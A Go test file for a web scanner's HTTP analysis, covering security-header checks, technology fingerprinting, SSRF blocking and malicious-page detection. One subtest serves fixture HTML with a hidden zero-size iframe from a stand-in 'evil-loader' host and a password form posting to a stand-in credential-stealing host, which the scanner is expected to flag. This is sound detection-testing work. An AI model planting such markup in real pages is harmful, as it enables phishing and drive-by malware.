// Copyright 2026 Denvora
// SPDX-License-Identifier: Apache-2.0

package domain

import (
	"context"
	"net/http"
	"net/http/httptest"
	"testing"
)

func TestAnalyzeHTTPAndTech(t *testing.T) {
	t.Run("hardened response detects nginx, next.js, and cloudflare cleanly", func(t *testing.T) {
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Server", "nginx/1.26")
			w.Header().Set("CF-Ray", "89abc-CGK")
			w.Header().Set("X-Powered-By", "Next.js")
			w.Header().Set("Content-Security-Policy", "default-src 'self'")
			w.Header().Set("X-Frame-Options", "DENY")
			w.Header().Set("X-Content-Type-Options", "nosniff")
			_, _ = w.Write([]byte(`<html><head><meta name="generator" content="Denvora Web"/></head><body><script src="/_next/static/app.js"></script></body></html>`))
		}))
		defer srv.Close()

		target, _ := NormalizeTarget(srv.URL, KindURL)
		out := AnalyzeHTTPAndTech(context.Background(), target, HTTPConfig{
			AllowLoopbackForTest: true,
		})
		if out.HTTPResult.Status != EnginePass || len(out.Findings) != 0 {
			t.Fatalf("expected HTTP PASS with no findings, got status=%s findings=%+v", out.HTTPResult.Status, out.Findings)
		}
		if len(out.Tech) < 3 {
			t.Fatalf("expected nginx, Cloudflare, Next.js tech clues, got %+v", out.Tech)
		}
	})

	t.Run("missing headers trigger hardening notice", func(t *testing.T) {
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("X-Powered-By", "Express")
			_, _ = w.Write([]byte(`<html><body>Hello</body></html>`))
		}))
		defer srv.Close()

		target, _ := NormalizeTarget(srv.URL, KindURL)
		out := AnalyzeHTTPAndTech(context.Background(), target, HTTPConfig{
			AllowLoopbackForTest: true,
		})
		if out.HTTPResult.Status != EngineWarn || len(out.Findings) != 1 || out.Findings[0].RuleID != "DOM-HTTP-MISSING-SEC-HEADERS" {
			t.Fatalf("expected DOM-HTTP-MISSING-SEC-HEADERS WARN, got status=%s findings=%+v", out.HTTPResult.Status, out.Findings)
		}
	})

	t.Run("strict SSRF client blocks loopback target", func(t *testing.T) {
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.WriteHeader(http.StatusOK)
		}))
		defer srv.Close()

		target, _ := NormalizeTarget(srv.URL, KindURL)
		out := AnalyzeHTTPAndTech(context.Background(), target, HTTPConfig{
			AllowLoopbackForTest: false,
		})
		if out.HTTPResult.Status != EngineFail || len(out.Findings) != 1 || out.Findings[0].RuleID != "DOM-HTTP-SSRF-BLOCKED" {
			t.Fatalf("expected DOM-HTTP-SSRF-BLOCKED FAIL, got status=%s findings=%+v", out.HTTPResult.Status, out.Findings)
		}
	})

	t.Run("detects executable payloads, hidden external iframes, and credential harvesting", func(t *testing.T) {
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/x-msdownload")
			w.Header().Set("Content-Security-Policy", "default-src 'self'")
			w.Header().Set("X-Frame-Options", "DENY")
			w.Header().Set("X-Content-Type-Options", "nosniff")
			_, _ = w.Write([]byte(`<html><body>
				<iframe width="0" height="0" src="https://evil-loader.example/drop.html"></iframe>
				<form action="https://steal-creds.example/collect"><input type="password" name="pw"></form>
			</body></html>`))
		}))
		defer srv.Close()

		target, _ := NormalizeTarget(srv.URL, KindURL)
		out := AnalyzeHTTPAndTech(context.Background(), target, HTTPConfig{
			AllowLoopbackForTest: true,
		})
		if out.HTTPResult.Status != EngineFail {
			t.Fatalf("expected EngineFail on executable+phishing+iframe payload, got %s", out.HTTPResult.Status)
		}
		found := map[string]bool{}
		for _, f := range out.Findings {
			found[f.RuleID] = true
		}
		for _, want := range []string{"DOM-HTTP-EXECUTABLE-PAYLOAD", "DOM-HTTP-HIDDEN-IFRAME", "DOM-HTTP-CREDENTIAL-EXFIL"} {
			if !found[want] {
				t.Fatalf("expected %s in HTTP findings, got %+v", want, out.Findings)
			}
		}
	})
}
